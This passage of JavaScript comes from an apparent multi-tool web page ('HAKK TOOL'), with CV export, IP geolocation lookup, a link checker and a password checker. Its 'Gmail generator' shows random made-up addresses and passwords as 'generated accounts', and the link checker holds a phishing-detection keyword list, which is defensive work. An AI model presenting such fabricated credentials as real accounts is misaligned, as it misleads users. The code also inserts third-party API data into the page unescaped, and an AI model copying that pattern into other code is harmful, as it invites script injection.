            const level = (parts.slice(1).join('|') || '').trim();
            const div = document.createElement('div');
            div.className = 'cv-lang-row';
            div.innerHTML = `<span>${escapeCVHtml(lang)}</span><span>: ${escapeCVHtml(level)}</span>`;
            output.appendChild(div);
        });
        updatePreviewScale(true);
    };
    input.addEventListener('input', update);
    update();
}

function escapeCVHtml(str) {
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
}

function loadJsPDF() {
    return new Promise((resolve, reject) => {
        if (window.jspdf && window.jspdf.jsPDF) {
            resolve(window.jspdf.jsPDF);
            return;
        }
        const script = document.createElement('script');
        script.src = 'https://cdnjs.cloudflare.com/ajax/libs/jspdf/2.5.1/jspdf.umd.min.js';
        script.onload = () => {
            if (window.jspdf && window.jspdf.jsPDF) {
                resolve(window.jspdf.jsPDF);
            } else {
                reject(new Error('jsPDF failed to initialize'));
            }
        };
        script.onerror = () => reject(new Error('Failed to load jsPDF'));
        document.head.appendChild(script);
    });
}

async function renderHighResCVCanvas(cvElement, paperColor) {
    const wrapper = document.getElementById('cv-builder-wrapper');
    const host = document.createElement('div');
    host.className = wrapper ? wrapper.className : 'cv-builder-wrapper';
    host.style.cssText = [
        'position: fixed',
        'left: -10000px',
        'top: 0',
        'width: 794px',
        'margin: 0',
        'padding: 0',
        'border: none',
        'background: transparent',
        'z-index: -1',
        'pointer-events: none'
    ].join(';');

    const clone = cvElement.cloneNode(true);
    clone.removeAttribute('id');
    clone.style.width = '794px';
    clone.style.minHeight = '1123px';
    clone.style.height = 'auto';
    clone.style.boxShadow = 'none';
    clone.style.borderRadius = '0';
    clone.style.transform = 'none';

    host.appendChild(clone);
    document.body.appendChild(host);

    try {
        if (document.fonts && document.fonts.ready) {
            await document.fonts.ready;
        }

        // Ensure profile photo in clone is strictly 1:1 square high-res so mobile html2canvas never stretches it
        const clonePhoto = clone.querySelector('.cv-photo-wrap img');
        if (clonePhoto && clonePhoto.src) {
            clonePhoto.src = await createCroppedSquarePhotoDataURL(clonePhoto.src, 800);
            clonePhoto.style.width = '137px';
            clonePhoto.style.height = '137px';
            clonePhoto.style.objectFit = 'fill';
        }

        const images = Array.from(clone.querySelectorAll('img'));
        await Promise.all(
            images.map((img) => (img.decode ? img.decode().catch(() => {}) : Promise.resolve()))
        );

        const exportWidth = 794;
        const exportHeight = Math.max(1123, clone.scrollHeight);
        clone.style.height = exportHeight + 'px';

        // Mobile browsers cap max canvas pixel area (~16.7M px). Scale 3 on mobile (~8M px) guarantees sharp output without downsampling.
        const isMobileDevice = /Mobi|Android|iPhone|iPad|iPod/i.test(navigator.userAgent) || window.innerWidth <= 768;
        const scalesToTry = isMobileDevice ? [3, 2] : [4, 3, 2];
        let lastError = null;

        for (const renderScale of scalesToTry) {
            try {
                return await html2canvas(clone, {
                    scale: renderScale,
                    useCORS: true,
                    allowTaint: true,
                    backgroundColor: paperColor,
                    width: exportWidth,
                    height: exportHeight,
                    windowWidth: exportWidth,
                    windowHeight: exportHeight,
                    scrollX: 0,
                    scrollY: 0,
                    logging: false
                });
            } catch (err) {
                lastError = err;
            }
        }

        throw lastError || new Error('High-resolution canvas render failed');
    } finally {
        host.remove();
    }
}

async function downloadCVAsImage() {
    if (typeof html2canvas === 'undefined') {
        showToast('⚠️ Image exporter is still loading. Please try again.');
        return;
    }
    const cvElement = document.getElementById('cv-document');
    if (!cvElement) return;

    const rawName = document.getElementById('cv-in-name')?.value.trim() || 'CV';
    const fileName = rawName.replace(/\s+/g, '_') + '_CV.png';
    const paperColor = document.getElementById('cv-in-paper-color')?.value || '#ffffff';

    showToast(
        currentCVLang === 'km'
            ? '⏳ កំពុងបង្កើតរូបភាព PNG កម្រិតច្បាស់ខ្ពស់...'
            : '⏳ Generating Ultra-HD A4 PNG...'
    );

    try {
        const canvas = await renderHighResCVCanvas(cvElement, paperColor);

        await new Promise((resolve) => {
            if (canvas.toBlob) {
                canvas.toBlob((blob) => {
                    if (blob) {
                        const url = URL.createObjectURL(blob);
                        const link = document.createElement('a');
                        link.download = fileName;
                        link.href = url;
                        document.body.appendChild(link);
                        link.click();
                        link.remove();
                        setTimeout(() => URL.revokeObjectURL(url), 4000);
                        resolve();
                    } else {
                        const link = document.createElement('a');
                        link.download = fileName;
                        link.href = canvas.toDataURL('image/png');
                        link.click();
                        resolve();
                    }
                }, 'image/png');
            } else {
                const link = document.createElement('a');
                link.download = fileName;
                link.href = canvas.toDataURL('image/png');
                link.click();
                resolve();
            }
        });

        showToast(
            currentCVLang === 'km'
                ? '📸 បានទាញយករូបភាព CV កម្រិតច្បាស់ខ្ពស់!'
                : '📸 Ultra-HD A4 PNG downloaded!'
        );
    } catch (err) {
        console.error('PNG export error:', err);
        showToast('⚠️ Failed to export PNG. Please try again.');
    }
}

async function downloadCVAsPDF() {
    const cvElement = document.getElementById('cv-document');
    if (!cvElement) return;

    const rawName = document.getElementById('cv-in-name')?.value.trim() || 'CV';
    const fileName = rawName.replace(/\s+/g, '_') + '_CV.pdf';
    const paperColor = document.getElementById('cv-in-paper-color')?.value || '#ffffff';

    if (typeof html2canvas === 'undefined') {
        const originalTitle = document.title;
        document.title = rawName + ' - CV';
        window.print();
        document.title = originalTitle;
        return;
    }

    showToast(
        currentCVLang === 'km'
            ? '⏳ កំពុងបង្កើតឯកសារ PDF កម្រិតច្បាស់ខ្ពស់...'
            : '⏳ Generating Ultra-HD zoomable PDF...'
    );

    try {
        const [JsPDF, canvas] = await Promise.all([
            loadJsPDF(),
            renderHighResCVCanvas(cvElement, paperColor)
        ]);

        const imgData = canvas.toDataURL('image/png');
        const pageWidth = 210;
        const calculatedHeight = (canvas.height * pageWidth) / canvas.width;
        const isStandardA4 = Math.abs(calculatedHeight - 297) <= 2;
        const pageHeight = isStandardA4 ? 297 : calculatedHeight;

        const pdf = new JsPDF({
            orientation: 'portrait',
            unit: 'mm',
            format: isStandardA4 ? 'a4' : [pageWidth, pageHeight],
            compress: true
        });

        pdf.addImage(imgData, 'PNG', 0, 0, pageWidth, pageHeight, undefined, 'FAST');
        pdf.save(fileName);

        showToast(
            currentCVLang === 'km'
                ? '✅ បានទាញយក PDF កម្រិតច្បាស់ខ្ពស់ជោគជ័យ!'
                : '✅ Ultra-HD PDF downloaded! Crisp at any zoom level.'
        );
    } catch (err) {
        console.error('PDF export error:', err);
        const originalTitle = document.title;
        document.title = rawName + ' - CV';
        window.print();
        document.title = originalTitle;
    }
}

// ==================== DARK MODE FUNCTIONS ====================
function toggleDarkMode() {
    const body = document.body;
    const toggleBtn = document.getElementById('darkModeToggle');
    
    if (toggleBtn) {
        toggleBtn.classList.add('rotating');
        setTimeout(() => { toggleBtn.classList.remove('rotating'); }, 500);
    }
    
    if (body.classList.contains('dark-mode')) {
        body.classList.remove('dark-mode');
        updateToggleButton(false);
        localStorage.setItem('darkMode', 'disabled');
        showToast('🌞 Light Mode Activated');
    } else {
        body.classList.add('dark-mode');
        updateToggleButton(true);
        localStorage.setItem('darkMode', 'enabled');
        showToast('🌙 Dark Mode Activated');
    }
}

function updateToggleButton(isDark) {
    const toggleBtn = document.getElementById('darkModeToggle');
    if (toggleBtn) {
        const icon = toggleBtn.querySelector('i');
        const text = toggleBtn.querySelector('.toggle-text');
        if (isDark) {
            icon.className = 'fas fa-sun';
            text.textContent = 'LIGHT';
        } else {
            icon.className = 'fas fa-moon';
            text.textContent = 'DARK';
        }
    }
}

function showToast(message) {
    let toastContainer = document.querySelector('.toast-container');
    if (!toastContainer) {
        toastContainer = document.createElement('div');
        toastContainer.className = 'toast-container';
        document.body.appendChild(toastContainer);
    }
    const toast = document.createElement('div');
    toast.className = 'toast';
    toast.innerHTML = `<i class="fas ${message.includes('🌙') ? 'fa-moon' : 'fa-sun'}"></i><span>${message}</span>`;
    toastContainer.appendChild(toast);
    setTimeout(() => { toast.remove(); }, 3000);
}

document.addEventListener('keydown', (e) => {
    if ((e.ctrlKey || e.metaKey) && e.shiftKey && e.key === 'D') {
        e.preventDefault();
        toggleDarkMode();
    }
});

// ==================== IP LOOKUP FUNCTIONS ====================
function renderIPResultHTML(ipObj) {
    return `
        <div class="info-section-panel">
            <div class="info-section-header">
                <i class="fas fa-satellite-dish" style="font-size: 22px;"></i>
                <span>IP INFORMATION</span>
            </div>
            <div class="ip-info-grid">
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-globe"></i> IP Address:</div>
                    <div class="ip-info-value">${ipObj.ip}</div>
                </div>
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-map-marker-alt"></i> Country:</div>
                    <div class="ip-info-value">${ipObj.country}</div>
                </div>
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-map"></i> Region:</div>
                    <div class="ip-info-value">${ipObj.region}</div>
                </div>
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-city"></i> City:</div>
                    <div class="ip-info-value">${ipObj.city}</div>
                </div>
                <div class="ip-info-card full-span">
                    <div class="ip-info-label"><i class="fas fa-wifi"></i> ISP:</div>
                    <div class="ip-info-value">${ipObj.isp}</div>
                </div>
                <div class="ip-info-card full-span">
                    <div class="ip-info-label"><i class="fas fa-building"></i> Organization:</div>
                    <div class="ip-info-value">${ipObj.org}</div>
                </div>
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-clock"></i> Timezone:</div>
                    <div class="ip-info-value">${ipObj.timezone}</div>
                </div>
                <div class="ip-info-card">
                    <div class="ip-info-label"><i class="fas fa-map-pin"></i> Coordinates:</div>
                    <div class="ip-info-value">${ipObj.coords}</div>
                </div>
            </div>
        </div>
        <div class="info-section-panel">
            <div class="info-section-header">
                <i class="fas fa-lightbulb" style="color: #fbbf24;"></i>
                <span>IP SUMMARY:</span>
            </div>
            <ul style="margin-left: 20px; line-height: 1.8;">
                <li>🌍 Located in ${ipObj.country}</li>
                <li>📡 ISP: ${ipObj.isp}</li>
                <li>🔒 ${ipObj.extra}</li>
            </ul>
        </div>
        <div class="developer-credit">
            <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
        </div>
    `;
}

async function lookupIP() {
    const ip = document.getElementById('ipInput').value.trim();
    if (!ip) { showError('ipError', '⚠️ PLEASE ENTER IP ADDRESS'); return; }

    showLoading('ipLoading', true);
    hideElement('ipResult'); hideElement('ipError');

    try {
        const proxyUrl = 'https://api.allorigins.win/get?url=';
        const targetUrl = `http://ip-api.com/json/${ip}?fields=status,country,regionName,city,isp,org,as,timezone,lat,lon,query`;
        
        const response = await fetch(proxyUrl + encodeURIComponent(targetUrl));
        const data = await response.json();
        const ipData = JSON.parse(data.contents);

        if (ipData.status !== 'success') throw new Error('Invalid IP Address');

        document.getElementById('ipInfo').innerHTML = renderIPResultHTML({
            ip: ipData.query,
            country: ipData.country,
            region: ipData.regionName,
            city: ipData.city,
            isp: ipData.isp,
            org: ipData.org || 'N/A',
            timezone: ipData.timezone,
            coords: `${ipData.lat}, ${ipData.lon}`,
            extra: ipData.org ? 'Organization: ' + ipData.org : 'No organization data'
        });
        showElement('ipResult');
        showLoading('ipLoading', false);
    } catch (error) {
        try {
            const fallbackResponse = await fetch(`https://ipapi.co/${ip}/json/`);
            const fallbackData = await fallbackResponse.json();
            if (fallbackData.error) throw new Error('Invalid IP');
            
            document.getElementById('ipInfo').innerHTML = renderIPResultHTML({
                ip: fallbackData.ip,
                country: fallbackData.country_name,
                region: fallbackData.region,
                city: fallbackData.city,
                isp: fallbackData.org || 'Unknown',
                org: fallbackData.org || 'N/A',
                timezone: fallbackData.timezone,
                coords: `${fallbackData.latitude}, ${fallbackData.longitude}`,
                extra: `Currency: ${fallbackData.currency || 'N/A'}`
            });
            showElement('ipResult');
        } catch (fallbackError) {
            showError('ipError', '⚠️ CANNOT FETCH IP INFORMATION. PLEASE TRY AGAIN.');
        } finally {
            showLoading('ipLoading', false);
        }
    }
}

async function getMyIP() {
    showLoading('ipLoading', true);
    hideElement('ipResult'); hideElement('ipError');
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        document.getElementById('ipInput').value = data.ip;
        lookupIP();
    } catch (error) {
        showError('ipError', '⚠️ CANNOT GET YOUR IP');
        showLoading('ipLoading', false);
    }
}

// ==================== GMAIL GENERATOR FUNCTIONS ====================
function generateAccounts(amount) {
    showLoading('gmailLoading', true);
    hideElement('gmailResult'); hideElement('gmailError');
    accounts = [];

    setTimeout(() => {
        let html = `
            <div class="info-section-panel">
                <div class="info-section-header">
                    <i class="fas fa-envelope-open-text" style="font-size: 22px;"></i>
                    <span>GENERATED ACCOUNTS</span>
                </div>
                <div class="account-stats">
                    <span><i class="fas fa-envelope"></i> ${amount} ACCOUNTS</span>
                    <span><i class="fas fa-clock"></i> ${new Date().toLocaleTimeString()}</span>
                </div>
        `;
        for (let i = 0; i < amount; i++) {
            const email = generateEmail();
            const password = generatePassword();
            accounts.push({email, password});
            html += `
                <div class="account-item">
                    <div class="account-number">
                        <i class="fas fa-hashtag"></i>
                        <span>ACCOUNT #${i + 1}</span>
                    </div>
                    <div class="account-email">
                        <i class="fas fa-envelope" style="color: #10b981;"></i>
                        <span>${email}</span>
                        <button class="btn-secondary" onclick="copyToClipboard('${email}')" aria-label="Copy Email">
                            <i class="fas fa-copy"></i>
                        </button>
                    </div>
                    <div class="account-password">
                        <i class="fas fa-lock" style="color: #f59e0b;"></i>
                        <span>${password}</span>
                        <button class="btn-secondary" onclick="copyToClipboard('${password}')" aria-label="Copy Password">
                            <i class="fas fa-copy"></i>
                        </button>
                    </div>
                </div>
            `;
        }
        html += `
                <div class="tool-action-row equal" style="margin-top: 15px; margin-bottom: 0;">
                    <button class="btn-secondary" onclick="copyAllAccounts()">
                        <i class="fas fa-copy"></i> COPY ALL
                    </button>
                    <button class="btn-secondary" onclick="exportAccounts()">
                        <i class="fas fa-download"></i> EXPORT TXT
                    </button>
                </div>
            </div>
            <div class="developer-credit">
                <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
            </div>
        `;
        document.getElementById('accountsList').innerHTML = html;
        showElement('gmailResult');
        showLoading('gmailLoading', false);
        showToast(`✅ ${amount} accounts generated successfully!`);
    }, 350);
}

function generateEmail() {
    const firstNames = ['john', 'jane', 'mike', 'sarah', 'david', 'emma', 'chris', 'lisa', 'kevin', 'amy', 'alex', 'jessica', 'ryan', 'olivia', 'daniel'];
    const lastNames = ['smith', 'johnson', 'williams', 'brown', 'jones', 'garcia', 'miller', 'davis', 'rodriguez', 'martinez'];
    const numbers = Math.floor(Math.random() * 9000) + 1000;
    const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
    const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
    return Math.random() > 0.5
        ? `${firstName}.${lastName}${numbers}@gmail.com`
        : `${firstName}${lastName}${Math.floor(Math.random() * 100)}@gmail.com`;
}

function generatePassword(length = 12) {
    const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*';
    let password = '';
    for (let i = 0; i < length; i++) {
        password += chars[Math.floor(Math.random() * chars.length)];
    }
    return password;
}

function generateStrongPassword() {
    const password = generatePassword(24);
    accounts = [{email: 'STRONG PASSWORD', password: password}];
    const html = `
        <div class="info-section-panel">
            <div class="info-section-header">
                <i class="fas fa-key" style="font-size: 22px;"></i>
                <span>STRONG PASSWORD</span>
            </div>
            <div class="single-gen-card">
                <i class="fas fa-lock" style="font-size: 32px; color: #10b981; margin-bottom: 10px;"></i>
                <div class="account-password" style="justify-content: center; font-size: 1.1em; padding: 14px; margin-bottom: 12px;">
                    <span>${password}</span>
                </div>
                <button class="btn-secondary" style="width: 100%;" onclick="copyToClipboard('${password}')">
                    <i class="fas fa-copy"></i> COPY PASSWORD
                </button>
            </div>
            <div class="developer-credit">
                <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
            </div>
        </div>
    `;
    document.getElementById('accountsList').innerHTML = html;
    showElement('gmailResult');
    showToast('🔐 Strong password generated!');
}

function generateUsername() {
    const prefixes = ['shadow', 'ghost', 'dragon', 'ninja', 'storm', 'phoenix', 'tiger', 'wolf', 'eagle', 'knight', 'cyber', 'phantom', 'dark', 'light', 'thunder'];
    const suffixes = ['x', 'z', 'pro', 'master', 'legend', 'warrior', 'hunter', 'slayer', 'rider', 'lord'];
    const prefix = prefixes[Math.floor(Math.random() * prefixes.length)];
    const suffix = suffixes[Math.floor(Math.random() * suffixes.length)];
    const number = Math.floor(Math.random() * 9000) + 1000;
    const username = prefix + number + suffix;
    accounts = [{email: 'USERNAME', password: username}];
    const html = `
        <div class="info-section-panel">
            <div class="info-section-header">
                <i class="fas fa-gamepad" style="font-size: 22px;"></i>
                <span>COOL USERNAME</span>
            </div>
            <div class="single-gen-card">
                <i class="fas fa-user" style="font-size: 32px; color: #764ba2; margin-bottom: 10px;"></i>
                <div style="font-size: 1.4em; font-weight: bold; margin-bottom: 12px; word-break: break-all;">
                    ${username}
                </div>
                <button class="btn-secondary" style="width: 100%;" onclick="copyToClipboard('${username}')">
                    <i class="fas fa-copy"></i> COPY USERNAME
                </button>
            </div>
            <div class="developer-credit">
                <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
            </div>
        </div>
    `;
    document.getElementById('accountsList').innerHTML = html;
    showElement('gmailResult');
    showToast('🎮 Cool username generated!');
}

function exportAccounts() {
    if (accounts.length === 0) { showError('gmailError', '⚠️ NO ACCOUNTS GENERATED YET'); return; }
    let text = 'GENERATED ACCOUNTS\n===================\nDEVELOPED BY @TH3Cen_cee\n\n';
    accounts.forEach((acc, index) => {
        text += `[${index + 1}] EMAIL: ${acc.email}\n    PASS: ${acc.password}\n-------------------\n`;
    });
    text += '\n⚡ HAKK TOOL ⚡ - DEVELOPED BY @TH3Cen_cee';
    const blob = new Blob([text], { type: 'text/plain' });
    const url = window.URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `accounts_${Date.now()}.txt`;
    a.click();
    window.URL.revokeObjectURL(url);
    showToast('📁 Accounts exported to TXT!');
}

function exportAccountsCSV() {
    if (accounts.length === 0) { showError('gmailError', '⚠️ NO ACCOUNTS GENERATED YET'); return; }
    let csv = 'Email,Password\n';
    accounts.forEach(acc => { csv += `"${acc.email}","${acc.password}"\n`; });
    const blob = new Blob([csv], { type: 'text/csv' });
    const url = window.URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `accounts_${Date.now()}.csv`;
    a.click();
    window.URL.revokeObjectURL(url);
    showToast('📊 Accounts exported to CSV!');
}

function copyAllAccounts() {
    if (accounts.length === 0) { showError('gmailError', '⚠️ NO ACCOUNTS GENERATED YET'); return; }
    let text = '';
    accounts.forEach((acc) => { text += `${acc.email}:${acc.password}\n`; });
    copyToClipboard(text);
    showToast(`📋 Copied ${accounts.length} accounts to clipboard!`);
}

function copyToClipboard(text) {
    navigator.clipboard.writeText(text).then(() => {
        showToast('✅ Copied to clipboard!');
    }).catch(() => {
        showError('gmailError', '⚠️ Copy failed');
    });
}

// ==================== LINK CHECKER FUNCTIONS ====================
function checkLink() {
    const link = document.getElementById('linkInput').value.trim();
    if (!link) { showError('linkError', '⚠️ PLEASE ENTER A URL'); return; }
    if (!link.startsWith('http')) { showError('linkError', '⚠️ URL MUST START WITH http:// OR https://'); return; }

    showLoading('linkLoading', true);
    hideElement('linkResult'); hideElement('linkError');

    setTimeout(() => {
        try {
            const analysis = analyzeLink(link);
            let resultHTML = `
                <div class="info-section-panel">
                    <div class="info-section-header">
                        <i class="fas fa-link" style="font-size: 20px;"></i>
                        <span>URL SCANNED</span>
                    </div>
                    <div class="link-url-card">
                        <i class="fas fa-globe" style="color: #667eea; margin-right: 8px;"></i>
                        <span>${escapeCVHtml(link)}</span>
                    </div>
                </div>
            `;
            if (analysis.safe) {
                resultHTML += `
                    <div style="background: linear-gradient(135deg, #10b98115, #10b98125); padding: 20px; border-radius: 12px; margin-bottom: 15px; text-align: center;">
                        <i class="fas fa-check-circle" style="font-size: 44px; color: #10b981;"></i>
                        <h3 style="margin: 10px 0 4px; color: #10b981;">✅ LINK LOOKS SAFE</h3>
                        <p style="opacity: 0.8;">No suspicious patterns detected</p>
                    </div>
                `;
            } else {
                resultHTML += `
                    <div style="background: linear-gradient(135deg, #ef444415, #ef444425); padding: 20px; border-radius: 12px; margin-bottom: 15px; text-align: center;">
                        <i class="fas fa-exclamation-triangle" style="font-size: 44px; color: #ef4444;"></i>
                        <h3 style="margin: 10px 0 4px; color: #ef4444;">⚠️ SUSPICIOUS LINK DETECTED</h3>
                    </div>
                `;
            }
            resultHTML += `
                <div class="info-section-panel">
                    <div class="info-section-header">
                        <i class="fas fa-exclamation-circle" style="color: #fbbf24;"></i>
                        <span>SCAN RESULTS:</span>
                    </div>
                    <div style="display: flex; flex-direction: column; gap: 8px;">
            `;
            analysis.warnings.forEach(warning => {
                const isWarning = warning.includes('⚠️');
                resultHTML += `
                    <div class="link-warning-item" style="border-left: 4px solid ${isWarning ? '#ef4444' : '#10b981'};">
                        <i class="fas ${isWarning ? 'fa-exclamation-circle' : 'fa-check-circle'}" style="color: ${isWarning ? '#ef4444' : '#10b981'}; margin-top: 3px;"></i>
                        <span>${warning}</span>
                    </div>
                `;
            });
            resultHTML += `
                    </div>
                </div>
                <div class="developer-credit">
                    <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
                </div>
            `;
            document.getElementById('linkInfo').innerHTML = resultHTML;
            showElement('linkResult');
        } catch (error) {
            showError('linkError', '⚠️ ERROR ANALYZING LINK');
        } finally {
            showLoading('linkLoading', false);
        }
    }, 500);
}

function analyzeLink(link) {
    const result = { safe: true, warnings: [] };
    const linkLower = link.toLowerCase();
    const phishingKeywords = ["login", "signin", "verify", "secure", "update", "confirm", "banking", "paypal", "amazon", "facebook", "google", "free", "bonus", "gift", "prize", "winner", "claim", "password", "account", "wallet", "bitcoin", "crypto", "urgent", "suspended", "limited", "unlock"];
    phishingKeywords.forEach(keyword => {
        if (linkLower.includes(keyword)) {
            result.warnings.push(`⚠️ Suspicious keyword detected: "${keyword}"`);
            result.safe = false;
        }
    });
    const suspiciousTLDs = [".xyz", ".top", ".club", ".online", ".site", ".live", ".tk", ".ml", ".ga", ".cf", ".gq", ".work", ".download", ".review", ".date", ".men"];
    try {
        const url = new URL(link);
        const domain = url.hostname;
        suspiciousTLDs.forEach(tld => {
            if (domain.endsWith(tld)) {
                result.warnings.push(`⚠️ Suspicious domain extension: ${tld}`);
                result.safe = false;
            }
        });
        const ipRegex = /^(\d{1,3}\.){3}\d{1,3}$/;
        if (ipRegex.test(domain)) {
            result.warnings.push(`⚠️ Link uses IP address instead of domain name`);
            result.safe = false;
        }
        const shorteners = ["bit.ly", "tinyurl", "tiny.cc", "goo.gl", "ow.ly", "is.gd", "buff.ly", "adf.ly", "shorte.st", "cutt.ly"];
        shorteners.forEach(shortener => {
            if (domain.includes(shortener)) {
                result.warnings.push(`⚠️ Shortened URL detected (${shortener})`);
                result.safe = false;
            }
        });
        if (!link.startsWith("https://")) {
            result.warnings.push(`⚠️ Website does not use HTTPS (not secure)`);
            result.safe = false;
        }
        const suspiciousPaths = ["/login.php", "/signin", "/verify", "/secure", "/update-info", "/confirm", "/wallet", "/payment"];
        suspiciousPaths.forEach(path => {
            if (linkLower.includes(path)) {
                result.warnings.push(`⚠️ Suspicious path detected: ${path}`);
                result.safe = false;
            }
        });
        const subdomainCount = domain.split('.').length - 2;
        if (subdomainCount > 2) {
            result.warnings.push(`⚠️ Unusual number of subdomains (${subdomainCount})`);
            result.safe = false;
        }
        const numbersInDomain = (domain.match(/\d/g) || []).length;
        if (numbersInDomain > 5) {
            result.warnings.push(`⚠️ Unusual amount of numbers in domain (${numbersInDomain})`);
            result.safe = false;
        }
    } catch (e) {
        result.warnings.push(`⚠️ Invalid URL format`);
        result.safe = false;
    }
    if (link.length > 200) {
        result.warnings.push(`⚠️ Very long URL (${link.length} characters)`);
        result.safe = false;
    }
    const specialChars = (link.match(/[%@!*$]/g) || []).length;
    if (specialChars > 5) {
        result.warnings.push(`⚠️ Unusual number of special characters (${specialChars})`);
        result.safe = false;
    }
    if (result.warnings.length === 0) {
        result.warnings.push("✅ No suspicious patterns detected");
    }
    return result;
}

// ==================== REPEAT WORD FUNCTIONS ====================
function generateRepeat() {
    const text = document.getElementById('repeatText').value.trim();
    let count = parseInt(document.getElementById('repeatCount').value);
    if (!text) { showError('repeatError', '⚠️ PLEASE ENTER SOME TEXT'); return; }
    if (isNaN(count) || count < 1) count = 1;
    if (count > 1000) {
        showError('repeatError', '⚠️ MAXIMUM LIMIT IS 1000 TIMES ONLY!');
        document.getElementById('repeatCount').value = 1000;
        return;
    }
    showLoading('repeatLoading', true);
    hideElement('repeatResult'); hideElement('repeatError');
    setTimeout(() => {
        try {
            const startTime = performance.now();
            let lines = [];
            for (let i = 1; i <= count; i++) { lines.push(`${i}. ${text}`); }
            const endTime = performance.now();
            const timeTaken = ((endTime - startTime) / 1000).toFixed(2);
            document.getElementById('repeatContent').textContent = lines.join('\n');
            document.getElementById('repeatCountDisplay').innerText = count;
            document.getElementById('repeatTimeDisplay').innerText = timeTaken;
            showElement('repeatResult');
        } catch (error) {
            showError('repeatError', '⚠️ ERROR GENERATING TEXT');
        } finally {
            showLoading('repeatLoading', false);
        }
    }, 100);
}

function clearRepeat() {
    document.getElementById('repeatText').value = '';
    document.getElementById('repeatCount').value = '100';
    hideElement('repeatResult');
    hideElement('repeatError');
}

function copyRepeat() {
    const content = document.getElementById('repeatContent').innerText;
    if (!content) { showError('repeatError', '⚠️ NO CONTENT TO COPY'); return; }
    copyToClipboard(content);
}

function downloadRepeat() {
    const content = document.getElementById('repeatContent').innerText;
    const text = document.getElementById('repeatText').value.trim();
    const count = document.getElementById('repeatCount').value;
    if (!content) { showError('repeatError', '⚠️ NO CONTENT TO DOWNLOAD'); return; }
    let header = `REPEATED TEXT\n================\nTEXT: "${text}"\nCOUNT: ${count} TIMES\nGENERATED: ${new Date().toLocaleString()}\nDEVELOPED BY @TH3Cen_cee\n================\n\n`;
    const blob = new Blob([header + content], { type: 'text/plain' });
    const url = window.URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `repeat_${Date.now()}.txt`;
    a.click();
    window.URL.revokeObjectURL(url);
    showToast('📁 Downloaded as TXT!');
}

// ==================== PASSWORD STRENGTH CHECKER ====================
function checkPasswordStrength() {
    const password = document.getElementById('passwordInput').value;
    if (!password) { showError('passwordError', '⚠️ PLEASE ENTER A PASSWORD'); return; }
    let strength = 0;
    let feedback = [];
    if (password.length >= 8) strength += 20; else if (password.length >= 6) strength += 10; else feedback.push('⚠️ Password is too short (min 8 characters)');
    if (/[A-Z]/.test(password)) strength += 20; else feedback.push('⚠️ Add uppercase letters');
    if (/[a-z]/.test(password)) strength += 20; else feedback.push('⚠️ Add lowercase letters');
    if (/\d/.test(password)) strength += 20; else feedback.push('⚠️ Add numbers');
    if (/[!@#$%^&*(),.?":{}|<>]/.test(password)) strength += 20; else feedback.push('⚠️ Add special characters (!@#$%^&*)');
    let strengthText = '', strengthColor = '', strengthIcon = '';
    if (strength >= 80) { strengthText = 'VERY STRONG'; strengthColor = '#10b981'; strengthIcon = '💪'; }
    else if (strength >= 60) { strengthText = 'STRONG'; strengthColor = '#3b82f6'; strengthIcon = '🔒'; }
    else if (strength >= 40) { strengthText = 'MEDIUM'; strengthColor = '#f59e0b'; strengthIcon = '⚠️'; }
    else if (strength >= 20) { strengthText = 'WEAK'; strengthColor = '#ef4444'; strengthIcon = '🔓'; }
    else { strengthText = 'VERY WEAK'; strengthColor = '#ef4444'; strengthIcon = '❌'; }
    let html = `
        <div style="text-align: center;">
            <div style="font-size: 44px; margin-bottom: 10px;">${strengthIcon}</div>
            <h3 style="color: ${strengthColor}; margin-bottom: 14px;">${strengthText}</h3>
            <div style="background: #e0e0e0; border-radius: 10px; height: 18px; margin-bottom: 18px; overflow: hidden;">
                <div style="background: ${strengthColor}; width: ${strength}%; height: 100%; transition: width 0.5s ease;"></div>
            </div>
            <p style="margin-bottom: 8px;"><strong>Strength Score:</strong> ${strength}/100</p>
            <p style="margin-bottom: 10px;"><strong>Length:</strong> ${password.length} characters</p>
    `;
    if (feedback.length > 0 && strength < 80) {
        html += `
            <div style="margin-top: 15px; padding: 12px; background: #fef3c7; border-radius: 10px; text-align: left;">
                <strong style="color: #92400e;">Tips to improve:</strong>
                <ul style="margin-top: 8px; margin-left: 20px; color: #555;">
                    ${feedback.map(f => `<li>${f}</li>`).join('')}
                </ul>
            </div>
        `;
    } else if (strength >= 80) {
        html += `
            <div style="margin-top: 15px; padding: 12px; background: #d1fae5; border-radius: 10px;">
                <strong style="color: #065f46;">✅ Excellent password!</strong>
                <p style="margin-top: 4px; color: #065f46;">Your password is very secure.</p>
            </div>
        `;
    }
    html += `
            <div class="developer-credit">
                <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
            </div>
        </div>
    `;
    document.getElementById('passwordInfo').innerHTML = html;
    showElement('passwordResult');
    hideElement('passwordError');
}

function togglePasswordVisibility() {
    const input = document.getElementById('passwordInput');
    input.type = input.type === 'password' ? 'text' : 'password';
}

// ==================== QR CODE FUNCTIONS ====================
function generateQRCode() {
    const text = document.getElementById('qrText').value.trim();
    if (!text) { showError('qrError', '⚠️ PLEASE ENTER TEXT OR URL'); return; }
    const qrSize = 256;
    const qrUrl = `https://api.qrserver.com/v1/create-qr-code/?size=${qrSize}x${qrSize}&data=${encodeURIComponent(text)}`;
    const html = `
